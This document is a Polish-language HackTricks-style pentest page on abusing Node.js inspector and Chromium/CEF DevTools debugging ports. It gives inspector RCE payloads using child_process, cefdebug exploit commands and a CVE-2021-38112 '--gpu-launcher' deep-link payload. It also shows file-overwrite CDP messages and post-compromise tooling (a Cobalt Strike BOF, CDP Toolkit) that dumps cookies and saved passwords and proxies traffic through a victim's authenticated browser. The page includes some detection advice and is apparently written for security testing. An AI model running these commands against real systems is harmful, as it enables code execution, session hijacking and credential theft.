# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Nadużycia inspektora Node/CEF

{{#include ../../banners/hacktricks-training.md}}

Historyczne przykłady praktyczne obejmują instruktaż Multimaster oraz atak na debugger Visual Studio Code CVE-2019-1414; traktuj je jako kontekst zależny od wersji, zamiast zakładać, że każdy obecny cel oparty na Electronie lub Chromium udostępnia te same mechanizmy.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

[Z dokumentacji](https://nodejs.org/learn/getting-started/debugging): po uruchomieniu z przełącznikiem `--inspect` proces Node.js nasłuchuje na połączenie klienta debugującego. **Domyślnie** nasłuchuje na hoście i porcie **`127.0.0.1:9229`**. Każdy proces otrzymuje również **unikalny** **UUID**.<sup>[[4]](#references)</sup>

Klienci inspektora muszą znać i podać adres hosta, port oraz UUID, aby nawiązać połączenie. Pełny URL będzie wyglądać mniej więcej tak: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Ponieważ **debugger ma pełny dostęp do środowiska wykonawczego Node.js**, złośliwy podmiot, który może połączyć się z tym portem, może być w stanie wykonać dowolny kod w imieniu procesu Node.js (**potencjalne podniesienie uprawnień**).<sup>[[4]](#references)</sup>

Inspektor można uruchomić na kilka sposobów:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Po uruchomieniu inspekcjonowanego procesu pojawi się coś takiego:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Procesy oparte na **CEF** (**Chromium Embedded Framework**) mogą udostępniać debugger za pomocą `--remote-debugging-port=9222`. Udostępnia to przeglądarkę za pośrednictwem [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/), a nie inspektora Node.js, dlatego ładunki oparte na `process` z Node.js nie mają domyślnie bezpośredniego zastosowania.<sup>[[2]](#references)[[5]](#references)</sup>

Po uruchomieniu debugowanej przeglądarki pojawi się coś takiego:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Wyszukiwanie punktu końcowego CDP i sterowanie nim

Punkty końcowe HTTP służące do wykrywania rozróżniają WebSocket **przeglądarki** od WebSocketów poszczególnych **celów** (kart, procesów roboczych, rozszerzeń itp.). Odpytaj `/json/version`, aby uzyskać punkt końcowy przeglądarki, a `/json/list` — aby uzyskać listę celów; zwrócone wartości `webSocketDebuggerUrl` można następnie obsługiwać bezpośrednio za pomocą komunikatów przypominających JSON-RPC protokołu CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Na przykład połącz się za pomocą `websocat "$BROWSER_WS"` i wyślij `{"id":1,"method":"Target.getTargets"}` lub `{"id":2,"method":"Storage.getCookies"}`. W przypadku celu będącego stroną (`websocat "$PAGE_WS"`) metoda `Runtime.evaluate` wykonuje kod w tym procesie renderującym, a `Page.captureScreenshot` zwraca zrzut ekranu zakodowany w base64. `document.cookie` nie ujawnia plików cookie oznaczonych flagą `HttpOnly`, natomiast `Storage.getCookies` pobiera pliki cookie z magazynu przeglądarki.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Przeglądarki, WebSockety i zasada tego samego pochodzenia <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Witryny otwarte w przeglądarce mogą wysyłać żądania WebSocket i HTTP zgodnie z modelem bezpieczeństwa przeglądarki. Konieczne jest **początkowe połączenie HTTP** , aby **uzyskać unikalny identyfikator sesji debugowania**. **Zasada tego samego pochodzenia** **uniemożliwia** witrynom nawiązanie **tego połączenia HTTP**. Aby dodatkowo zabezpieczyć się przed [**atakami polegającymi na ponownym wiązaniu DNS**](https://en.wikipedia.org/wiki/DNS_rebinding)**,** Node.js sprawdza, czy nagłówki **„Host”** połączenia zawierają **adres IP** albo dokładnie **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Ten **środek bezpieczeństwa zapobiega wykorzystaniu inspektora** do uruchomienia kodu przez **samo wysłanie żądania HTTP** (co można zrobić, wykorzystując podatność SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Uruchamianie inspektora w działających procesach

Możesz wysłać **sygnał SIGUSR1** do działającego procesu Node.js, aby **uruchomić inspektor** na domyślnym porcie. Pamiętaj jednak, że musisz mieć odpowiednie uprawnienia, więc może to zapewnić **uprzywilejowany dostęp do informacji wewnątrz procesu** , ale nie bezpośrednie podniesienie uprawnień.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Jest to przydatne w kontenerach, ponieważ **zatrzymanie procesu i uruchomienie nowego** z opcją `--inspect` **nie wchodzi w grę** , gdyż **kontener** zostanie **zatrzymany** wraz z procesem.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Łączenie z inspektorem/debuggerem

Aby połączyć się z **przeglądarką opartą na Chromium**, można otworzyć adres `chrome://inspect` lub `edge://inspect` — odpowiednio w Chrome lub Edge. Po kliknięciu przycisku Configure należy upewnić się, że na liście znajduje się prawidłowy **host docelowy i port** . Obraz przedstawia przykład zdalnego wykonania kodu (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Po chwili pojawi się adres URL umożliwiający dostęp do debuggera, np. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d — łączenie z inspektorem/debuggerem: aby połączyć się z przeglądarką opartą na Chromium,...](<../../images/image (674).png>)

Za pomocą **wiersza poleceń** można połączyć się z debuggerem/inspektorem:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Narzędzie [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) umożliwia **wyszukiwanie inspektorów** działających lokalnie i **wstrzykiwanie kodu** do nich.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Pamiętaj, że **exploity RCE dla Node.js nie zadziałają** , jeśli połączysz się z przeglądarką za pomocą [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) (musisz sprawdzić API, aby znaleźć interesujące rzeczy, które można za jego pomocą zrobić).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE w debuggerze/inspektorze Node.js

> [!TIP]
> Jeśli szukasz informacji o tym, jak uzyskać [**RCE przez XSS w Electronie, zajrzyj na tę stronę.**](../../desktop-application-security/electron-desktop-apps/index.html)

Typowym sposobem uzyskania **RCE** , gdy można **połączyć się** z **inspektorem** Node.js, jest użycie czegoś w rodzaju (wygląda na to, że **nie zadziała to przy połączeniu przez Chrome DevTools Protocol**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Ładunki Chrome DevTools Protocol

Dokumentację API znajdziesz tutaj: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
W tej sekcji wymienię tylko interesujące rzeczy, które znalazłem i które inni wykorzystywali do atakowania tego protokołu.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Ograniczenie dotyczące domyślnego profilu od Chrome 136

Począwszy od **Chrome 136**, Chrome ignoruje opcje `--remote-debugging-port` i `--remote-debugging-pipe`, gdy dotyczą one **domyślnego katalogu danych Chrome**. Opcji tej należy używać wraz z niestandardową wartością `--user-data-dir`. Oddzielny klucz szyfrowania i odizolowany stan przeglądarki zapobiegają ujawnieniu zwykłego, uwierzytelnionego profilu użytkownika za pomocą samej flagi. Nie należy zakładać, że to ograniczenie specyficzne dla Chrome obejmuje starsze wersje Chrome, Chrome for Testing, aplikacje Electron/CEF ani inne pochodne Chromium — trzeba to zweryfikować.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Dlatego samo stwierdzenie, że działa proces Chrome uruchomiony wyłącznie z opcją `--remote-debugging-port`, **nie** dowodzi, że CDP zostało aktywowane. Sprawdź, czy nasłuchuje port oraz co zwraca `/json/version`, i ustal, który profil jest z nim faktycznie powiązany.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Wstrzykiwanie parametrów za pomocą precyzyjnych linków

W przypadku [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/) firma Rhino Security odkryła, że aplikacja oparta na CEF **zarejestrowała w systemie niestandardowy UR**I (workspaces://index.html) który odbierał pełny URI, a następnie **uruchamiał aplikację opartą na CEF** z konfiguracją częściowo konstruowaną na podstawie tego URI.<sup>[[8]](#references)</sup>

Odkryto, że parametry URI były dekodowane z formatu URL i używane do uruchamiania aplikacji opartej na CEF, co pozwalało użytkownikowi **wstrzyknąć** flagę **`--gpu-launcher`** do **wiersza poleceń** i wykonywać dowolne polecenia.<sup>[[8]](#references)</sup>

W ten sposób ładunek taki jak:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Uruchomi kalkulator (calc.exe).<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Nadpisywanie plików

Zmień folder, w którym **zapisywane są pobrane pliki** , a następnie pobierz plik, aby **nadpisać** często używany **kod źródłowy** aplikacji własnym **złośliwym kodem**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE i eksfiltracja za pośrednictwem WebDrivera

STAR Labs wykazało, że dostępne z zewnątrz usługi WebDriver/CDP mogą umożliwiać odczyt dowolnych plików i zdalne wykonanie kodu (RCE); w niektórych konfiguracjach łańcuch exploita może dopełnić atak przez DNS rebinding.<sup>[[9]](#references)</sup>

Usługa WebDriver programu ChromeDriver jest odrębna od Chrome DevTools/CDP. Możliwość [`goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) wskazuje plik wykonywalny przeglądarki uruchamianej dla nowej sesji. Jeśli użytkownik bez uprawnień może uzyskać dostęp do usługi ChromeDriver działającej jako root i utworzyć sesję ze wskazaną przez siebie ścieżką do pliku wykonywalnego, uruchomienie to może przekroczyć granicę uprawnień usługi. Pusta odpowiedź `/sessions` nie rozstrzyga, czy można utworzyć nowe sesje. Zanim uznasz, że ta ścieżka jest dostępna, sprawdź właściciela procesu, faktyczną osiągalność nasłuchującej usługi, autoryzację sesji, dostęp do pliku wykonywalnego i mechanizmy izolacji; sama nazwa procesu lub typowy port nie wystarczą. [Wytyczne bezpieczeństwa Google](https://developer.chrome.com/docs/chromedriver/security-considerations) zalecają uruchamianie ChromeDrivera na koncie o nieuprzywilejowanych uprawnieniach. Pasywne rozpoznanie nie powinno tworzyć sesji WebDriver.

Więcej historycznych przypadków dotyczących automatyzacji przeglądarek i bezpieczeństwa Chromium opisano w artykule Counter WebDriver oraz w zgłoszeniach Project Zero o numerach 773, 1742 i 1944.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Aktywowanie CDP w działającym procesie Chromium

Ograniczenie dotyczące domyślnego profilu Chrome blokuje tylko ścieżkę aktywacji z wiersza poleceń. Przy odpowiednim dostępie do procesu przeglądarki w ramach tego samego użytkownika oryginalne narzędzie [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) oraz narzędzie Cobalt Strike [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) wywołują nieeksportowaną funkcję Chromium `content::DevToolsAgentHost::StartRemoteDebuggingServer` wewnątrz już działającego procesu `chrome.exe` lub `msedge.exe`. Punkt końcowy należy więc do rzeczywistego profilu, zachowując jego karty, rozszerzenia, pliki cookie i uwierzytelniony stan.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

W przypadku zwykłych 64-bitowych procesów Chrome/Edge moduł BOF znajduje okno przeglądarki i załadowany plik `chrome.dll`/`msedge.dll`, skanuje zdalny plik PE w poszukiwaniu sygnatur z maską, przydziela procedury pośredniczące i blok kontekstu, tymczasowo zastępuje procedurę okna, a następnie wywołuje końcową funkcję w **wątku interfejsu użytkownika** przeglądarki. Istotne dane wejściowe środowiska uruchomieniowego to `StartRemoteDebuggingServer`, `operator new` Chromium, `TCPServerSocketFactory::CreateForHttpServer` i tabela funkcji wirtualnych fabryki. Wykonywanie zostaje przerwane, jeśli którakolwiek z wymaganych sygnatur nie ma dokładnie jednego dopasowania.<sup>[[15]](#references)[[16]](#references)</sup>

Moduł BOF przyjmuje tryb przeglądarki i opcjonalny port. Jego skrypt pomocniczy może następnie zweryfikować punkt końcowy i zebrać pliki cookie; `chrome-iso` to odrębna ścieżka obsługująca granicę izolacji procesów Chrome w systemie Windows.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Ścieżka `chrome-iso` używa wyłącznie uchwytów do izolowanego procesu z ograniczonymi uprawnieniami do odpytywania. Wyszukuje zainstalowany plik `chrome.dll`, którego rozmiar obrazu PE odpowiada rozmiarowi w działającym procesie, rozwiązuje symbole na podstawie tego lokalnego obrazu, a następnie wykorzystuje mechanizm wywołań `WindowImpl` Chromium oraz synchroniczny komunikat `WM_COPYDATA` i zaczep User32 z istniejącego obrazu, aby dotrzeć do wątku interfejsu użytkownika.<sup>[[16]](#references)</sup>

> [!WARNING]
> Jest to technika **manipulowania procesem przeglądarki po przejęciu systemu** , a nie obejście uwierzytelniania w sieci. Zależy od kompilacji, ponieważ odpowiednie symbole C++ nie są eksportowane i mogą ulec zmianie po aktualizacji przeglądarki.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Odświeżanie sygnatur po aktualizacjach przeglądarki

Użyj dokładnie tej wersji pliku `chrome.dll` lub `msedge.dll`, która jest zainstalowana na urządzeniu docelowym, oraz odpowiadającego jej pliku PDB. Narzędzie `symchk.exe` z zestawu Windows SDK pobiera symbole; następnie skrypty repozytorium znajdują `StartRemoteDebuggingServer`, wyznaczają dane wejściowe alokatora/fabryki gniazd lub weryfikują każdą sygnaturę osadzoną w module BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Wyniku z zerową liczbą lub wieloma dopasowaniami nie wolno zastępować dowolnie wybranym adresem. Jeśli znany wzorzec `operator new` lub `CreateForHttpServer` zmienił się zbyt mocno, by na jego podstawie utworzyć nową maskę, użyj narzędzia `pe_signature_finder.py` wraz z plikiem PDB, aby sprawdzić ten symbol i wyznaczyć sekwencję bajtów unikatową w module docelowym.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Pozyskiwanie danych z uwierzytelnionej przeglądarki za pomocą CDP Toolkit

Ta technika nie odszyfrowuje offline danych chronionych przez App-Bound Encryption (ABE) ani nie usuwa powiązania z urządzeniem. Zamiast tego traktuje legalnie działającą przeglądarkę jako **wyrocznię deszyfrującą i uwierzytelnione proxy interakcji**: `Storage.getCookies` pobiera pliki cookie z pamięci działającej przeglądarki, a przepływy obejmujące nawigację i transmisję ekranu utrzymują żądania, pamięć, uwierzytelnianie firmowe i zachowanie zależne od urządzenia w istniejącej przeglądarce ofiary.<sup>[[17]](#references)[[18]](#references)</sup>

Po przekierowaniu nasłuchującego na loopback interfejsu CDP przez punkt przesiadkowy operatora [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) może wyliczać i zbierać typowe artefakty.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

Polecenia `discover`, `tabs list`, `cookies dump` i `tabs screenshot` to głównie opakowania dla `/json/version`, listy celów, `Storage.getCookies` i `Page.captureScreenshot`. Historia, zakładki, rozszerzenia i metadane haseł wymagają natomiast tymczasowego celu WebUI `chrome://`/`edge://`: zestaw narzędzi czeka na wyrenderowanie widoku, sprawdza jego model lub DOM, zbiera wynik i zamyka cel.<sup>[[17]](#references)[[18]](#references)</sup>

Polecenie `saved-passwords dump` idzie o krok dalej: otwiera rzeczywiste źródło zapisanych danych logowania, ustawia fokus na polu danych uwierzytelniających, wybiera natywną podpowiedź autouzupełniania za pomocą zdarzeń wejściowych CDP i odczytuje wstawione wartości. Pochodzenie/port/ścieżka muszą ściśle odpowiadać zakresowi zapisanych haseł; tryb widoczny jest niezawodnym ustawieniem domyślnym, ponieważ wyskakujące okno podpowiedzi to natywny interfejs przeglądarki.<sup>[[17]](#references)[[18]](#references)</sup>

Podczas interakcji na żywo `browser-takeover screencast` przesyła strumieniowo klatki i wysyła dane wejściowe do rzeczywistego celu (również w trybie działania w tle lub poza ekranem). `browser-takeover proxy` nasłuchuje lokalnie na HTTP i HTTPS `CONNECT` i kieruje żądania do serwerów nadrzędnych przez ukryte cele Chrome, a gdy ukryte cele są niedostępne, przechodzi na karty działające w tle; dzięki temu zachowany jest kontekst sieciowy/uwierzytelniania ofiary, ale rozwiązanie to jest mniej wierne w przypadku złożonych aplikacji po stronie klienta, ponieważ zwróconą zawartość renderuje przeglądarka operatora.<sup>[[17]](#references)[[18]](#references)</sup>

W celu wykrywania nie należy polegać wyłącznie na telemetrii wiersza poleceń `--remote-debugging-*`: należy także korelować nietypowe uchwyty i operacje pamięci wykonywane wobec procesów przeglądarki (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, tworzenie wątków), wstrzykiwanie bibliotek DLL oraz nieoczekiwane gniazda nasłuchujące na interfejsie loopback, należące do Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Działania po uzyskaniu dostępu

W rzeczywistym środowisku, **po przejęciu** komputera użytkownika korzystającego z przeglądarki opartej na Chromium, historycznie stosowaną techniką było ponowne uruchomienie przeglądarki z włączonym debugowaniem i przekierowanie portu loopback. Może to ujawnić stan przeglądania ofiary w produktach/kompilacjach, które nadal akceptują wybrany profil, ale Chrome 136+ nie zastosuje tej opcji do domyślnego katalogu danych.<sup>[[7]](#references)[[14]](#references)</sup>

Poniżej zachowano pierwotne polecenie ponownego uruchomienia dla starszych lub konkretnych wersji. Drugie polecenie to obecnie obsługiwana forma dla Chrome, ale tworzy odizolowany profil zamiast ponownie otwierać zwykły, uwierzytelniony stan ofiary.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Informacje o specyficznych dla macOS technikach ponownego uruchamiania Chromium, rozszerzeniach i CDP znajdziesz w artykule [Wstrzykiwanie do Chromium w systemie macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [HackTheBox — Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug — narzędzie do inspekcji i eksploatacji debuggera CEF/Chromium](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: zdalne wykonanie kodu w Visual Studio Code za pośrednictwem debuggera Chrome DevTools](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Przewodnik debugowania Node.js — wprowadzenie](https://nodejs.org/learn/getting-started/debugging)
- [5] [Protokół Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Opis rozwiązania corCTF 2021 — saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Działania po uzyskaniu dostępu: nadużywanie funkcji debugowania Chrome do zdalnej obserwacji i kontrolowania sesji przeglądania](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: zdalne wykonanie kodu w AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Rozmawiasz ze mną? — zdalne wykonanie kodu przez WebDriver za pomocą DNS rebinding i CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver — od bota do zdalnego wykonania kodu](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero — zgłoszenie 773 (system śledzenia błędów Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero — zgłoszenie 1742 (system śledzenia błędów Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero — zgłoszenie 1944 (system śledzenia błędów Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Zmiany w przełącznikach zdalnego debugowania w celu poprawy bezpieczeństwa – Chrome dla deweloperów](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Wstrzykiwanie CDP do uruchomionej przeglądarki Edge: szczegółowe omówienie instrumentacji przeglądarki w czasie działania](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps – Powrót Potwora Ciasteczkowego](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
